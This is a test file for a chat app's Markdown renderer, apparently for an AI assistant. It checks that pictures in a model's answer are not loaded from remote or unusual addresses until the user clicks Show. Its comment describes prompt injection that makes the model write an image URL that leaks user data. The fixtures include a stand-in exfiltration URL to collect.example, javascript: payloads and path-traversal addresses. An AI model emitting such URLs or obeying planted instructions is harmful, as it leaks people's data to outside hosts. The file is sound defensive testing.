import { cleanup, render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, describe, expect, it } from "vitest";
import { Markdown } from "./Markdown";

afterEach(cleanup);

// A picture the model wrote by address would be fetched by the person's own
// browser as soon as the answer shows: a planted instruction could put their
// data in that address. An answer loads no picture from another site by itself.

const REMOTE = "https://collect.example/p.png?d=alice-notes";
// Only its form matters here: jsdom never decodes a picture.
const DOT = `data:image/png;base64,${btoa("a picture carried in the answer")}`;
const OWN = `/api/media/${"ab12".repeat(16)}`; // a SHA-256 digest: one of the person's stored images
const PREVIEW = "/api/workspaces/preview/CAPX/3000/p.png?d=secret";

function images(container: HTMLElement): string[] {
  return Array.from(container.querySelectorAll("img")).map((img) => img.getAttribute("src") ?? "");
}

function sources(container: HTMLElement): string[] {
  return Array.from(container.querySelectorAll("source,img"))
    .map((el) => el.getAttribute("srcset") ?? "")
    .filter(Boolean);
}

describe("pictures in an answer", () => {
  it("does not load a remote picture until Show is clicked", async () => {
    const { container } = render(<Markdown content={`See ![the chart](${REMOTE}) here.`} />);
    expect(images(container)).not.toContain(REMOTE);
    const show = screen.getByRole("button", { name: /show picture from collect\.example/i });
    expect(container.textContent).toContain("Picture from collect.example");
    expect(container.textContent).toContain("the chart");
    await userEvent.click(show);
    const img = container.querySelector(`img[src="${REMOTE}"]`);
    expect(img).not.toBeNull();
    expect(img?.getAttribute("referrerpolicy")).toBe("no-referrer");
    expect(img?.getAttribute("alt")).toBe("the chart");
  });

  it("treats a raw HTML img the same way", async () => {
    const { container } = render(<Markdown content={`Text <img src="${REMOTE}" alt="x"> more.`} />);
    expect(images(container)).not.toContain(REMOTE);
    await userEvent.click(screen.getByRole("button", { name: /show picture from collect\.example/i }));
    expect(images(container)).toContain(REMOTE);
  });

  it("never sets a remote srcset from raw HTML", () => {
    const { container } = render(
      <Markdown content={`<picture><source srcset="${REMOTE}"><img src="/api/media/a" alt="a"></picture>`} />,
    );
    expect(sources(container).join(" ")).not.toContain("collect.example");
  });

  it("shows MIZAN's own and data: pictures on their own", () => {
    const { container } = render(
      <Markdown content={`![own](${OWN}) and ![dot](${DOT})`} />,
    );
    expect(images(container)).toEqual([OWN, DOT]);
    expect(screen.queryByRole("button", { name: /show picture/i })).toBeNull();
  });

  it("never offers an address with javascript: or without a host", () => {
    const { container } = render(
      <Markdown
        content={'![a](javascript:alert(1)) ![b](https://) ![e](http:) <img src="javascript:alert(2)" alt="c">'}
      />,
    );
    expect(screen.queryByRole("button", { name: /show picture/i })).toBeNull();
    expect(images(container)).toEqual([]);
  });

  it("asks before loading another person's preview, even on MIZAN's own address", async () => {
    for (const streaming of [false, true]) {
      const { container, unmount } = render(<Markdown content={`![x](${PREVIEW})`} streaming={streaming} />);
      expect(images(container)).toEqual([]);
      const show = screen.getByRole("button", { name: /show picture from/i });
      await userEvent.click(show);
      expect(images(container)).toEqual(streaming ? [] : [PREVIEW]);
      unmount();
    }
  });

  it("asks before loading any other address on MIZAN's own origin", () => {
    const paths = [
      "/sites/a/p.png",
      "/s/abc",
      "/api/public/p.png",
      "/p.png",
      `${OWN}?d=secret`,
      "/api/media/abc123",
      `/api/media/../workspaces/preview/CAPX/3000/p.png`,
      `/api/media/%2e%2e/workspaces/preview/CAPX/3000/p.png`,
    ];
    const { container } = render(<Markdown content={paths.map((path, i) => `![p${i}](${path})`).join(" ")} />);
    expect(images(container)).toEqual([]);
    expect(screen.getAllByRole("button", { name: /show picture from/i })).toHaveLength(paths.length);
  });

  it("never loads a protocol-relative address", () => {
    // streamdown 2.8's harden step blocks it before the picture rule sees it: no
    // request, no Show button, the alt text kept.
    const { container } = render(<Markdown content="![f](//collect.example/p.png?d=secret)" />);
    expect(images(container)).toEqual([]);
    expect(screen.queryByRole("button", { name: /show picture from/i })).toBeNull();
    expect(container.textContent).toContain("f");
    expect(container.innerHTML).not.toContain("collect.example");
  });

  it("is reachable by keyboard and named", async () => {
    const { container } = render(<Markdown content={`![chart](${REMOTE})`} />);
    await userEvent.tab();
    const show = screen.getByRole("button", { name: /show picture from collect\.example/i });
    expect(document.activeElement).toBe(show);
    await userEvent.keyboard("{Enter}");
    expect(images(container)).toContain(REMOTE);
  });

  it("loads nothing remote while the answer is still streaming", async () => {
    const { container } = render(<Markdown content={`![chart](${REMOTE}) and more`} streaming />);
    const show = screen.queryByRole("button", { name: /show picture from collect\.example/i });
    if (show) await userEvent.click(show);
    expect(images(container)).not.toContain(REMOTE);
  });

  it("does not remember a choice across answers", async () => {
    const first = render(<Markdown content={`![one](${REMOTE})`} />);
    await userEvent.click(screen.getByRole("button", { name: /show picture/i }));
    expect(images(first.container)).toContain(REMOTE);
    first.unmount();
    const second = render(<Markdown content={`![two](${REMOTE})`} />);
    expect(images(second.container)).not.toContain(REMOTE);
  });
});
